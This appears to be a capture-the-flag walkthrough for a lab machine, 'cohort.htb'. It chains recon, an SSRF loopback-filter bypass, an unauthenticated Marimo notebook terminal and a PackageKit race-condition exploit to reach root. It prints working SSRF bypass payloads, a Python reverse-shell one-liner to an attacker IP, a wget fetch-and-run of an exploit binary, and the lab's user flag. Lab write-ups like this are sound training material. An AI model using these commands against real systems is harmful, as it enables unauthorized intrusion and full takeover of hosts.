1. Reconnaissance
1.1 Port Scanning
Command
nmap -sVC -T4 -p- 10.129.3.253
Results
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp  open  http     nginx 1.24.0 (Ubuntu)
443/tcp open  ssl/http nginx 1.24.0 (Ubuntu)

ssl-cert:
CN = cohort.htb
SAN = cohort.htb, *.cohort.htb
Findings
SSH available
HTTP/HTTPS running nginx
Wildcard SSL certificate suggests additional virtual hosts/subdomains
1.2 Configure Local DNS Resolution
echo "10.129.3.253 cohort.htb" | sudo tee -a /etc/hosts

Purpose:

Resolve cohort.htb
Allow HTTPS certificate validation
2. Web Enumeration
2.1 Directory Enumeration
Initial Scan
gobuster dir \
-u https://cohort.htb \
-w /usr/share/wordlists/dirb/common.txt \
-k
Observation

The application is a Single Page Application (SPA).

Every unknown route returned:

200 OK
908 bytes
Filter Wildcard Responses
gobuster dir \
-u https://cohort.htb \
-w /usr/share/wordlists/dirb/common.txt \
-k \
--exclude-length 908
Discovered Endpoints
/api
/assets
/status (403)
2.2 API Enumeration
Enumerate API
gobuster dir \
-u https://cohort.htb/api \
-w /usr/share/wordlists/dirb/common.txt \
-k \
--exclude-length 47
Result
/health
Verify
curl -k https://cohort.htb/api/health

Response

{
  "ok": true,
  "service": "cohort-insights"
}
3. SSRF Discovery
3.1 Identify the SSRF Endpoint

Discovered endpoint:

POST /api/validate
Test Request
curl -k -X POST https://cohort.htb/api/validate \
-H "Content-Type: application/json" \
-d '{"url":"http://127.0.0.1"}'

Response

{
    "ok": false,
    "message": "Internal or loopback addresses are not permitted."
}
Analysis

The endpoint performs server-side HTTP requests but blocks localhost.

3.2 Loopback Filter Bypass

The filter only checked for the literal string:

127.0.0.1

It did not normalize IP addresses.

Successful Payloads
0.0.0.0
curl -k -X POST https://cohort.htb/api/validate \
-H "Content-Type: application/json" \
-d '{"url":"http://0.0.0.0"}'
Shortened IPv4
-d '{"url":"http://127.1"}'
URL Encoding
-d '{"url":"http://127%2E0%2E0%2E1"}'
Response
{
  "ok": true,
  "fetched_status":200,
  "message":"Source reachable."
}

The SSRF protection was successfully bypassed.

4. Internal Service Discovery

Using SSRF to access:

http://0.0.0.0/status
curl -k -X POST https://cohort.htb/api/validate \
-H "Content-Type: application/json" \
-d '{"url":"http://0.0.0.0/status"}'

Response exposed nginx upstream configuration:

{
  "upstreams": [
    {
      "host":"cohort.htb"
    },
    {
      "target":"127.0.0.1:5000"
    },
    {
      "host":"nb-1be3782a8afd3ad5.cohort.htb",
      "target":"127.0.0.1:8888"
    }
  ]
}
Internal Virtual Host
nb-1be3782a8afd3ad5.cohort.htb

Add it locally:

echo "10.129.3.253 nb-1be3782a8afd3ad5.cohort.htb" | sudo tee -a /etc/hosts
5. Initial Access
5.1 Identify the Notebook Service

The internal vhost was running:

Marimo Notebook

A vulnerable version exposed:

/terminal/ws

Affected by:

CVE-2026-39987

Unauthenticated WebSocket terminal access.

5.2 Connect to the Terminal
websocat -k \
wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws

Result:

Shell as user: marimo
5.3 Obtain a Stable Reverse Shell
Listener
nc -lvnp 4444
Reverse Shell
python3 -c "import pty,socket,os;
s=socket.socket();
s.connect(('10.10.16.162',4444));
os.dup2(s.fileno(),0);
os.dup2(s.fileno(),1);
os.dup2(s.fileno(),2);
pty.spawn('/bin/bash')"
Stabilization
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
Ctrl + Z
stty raw -echo
fg
6. User Flag
cat /home/marimo/user.txt
3353063c39bb6118bc6ddc12ba7393dc
7. Privilege Escalation
7.1 Enumerate Installed Packages
dpkg -l | grep packagekit

Output

hi packagekit 1.2.8-2ubuntu1.2

Observation:

Package is held (hi)
Deliberately pinned vulnerable version

Associated vulnerability:

CVE-2026-41651

PackageKit TOCTOU race condition.

7.2 Prepare the Exploit
CVE-2026-41651

7.3 Transfer the Exploit

Attacker

python3 -m http.server 8080

Target

wget http://10.10.16.162:8080/exploit \
-O /tmp/exploit

chmod +x /tmp/exploit

7.4 Execute
/tmp/exploit

Expected output

SUCCESS — SUID bash created

The authentication error appears afterwards:

PK error 48

This is expected because the race condition succeeds before the authorization completes.

8. Root Access

Run the generated SUID bash:

/tmp/.suid_bash -p

Verify:

whoami
root

Retrieve root flag:

cat /root/root.txt

0. Attack Chain
Nmap
        │
        ▼
Web Enumeration
        │
        ▼
/api/validate
        │
        ▼
SSRF
        │
        ▼
Bypass localhost filter
        │
        ▼
Access /status
        │
        ▼
Leak internal notebook vhost
        │
        ▼
Marimo WebSocket
        │
        ▼
Shell as marimo
        │
        ▼
PackageKit Enumeration
        │
        ▼
CVE-2026-41651
        │
        ▼
SUID Bash
        │
        ▼
Root
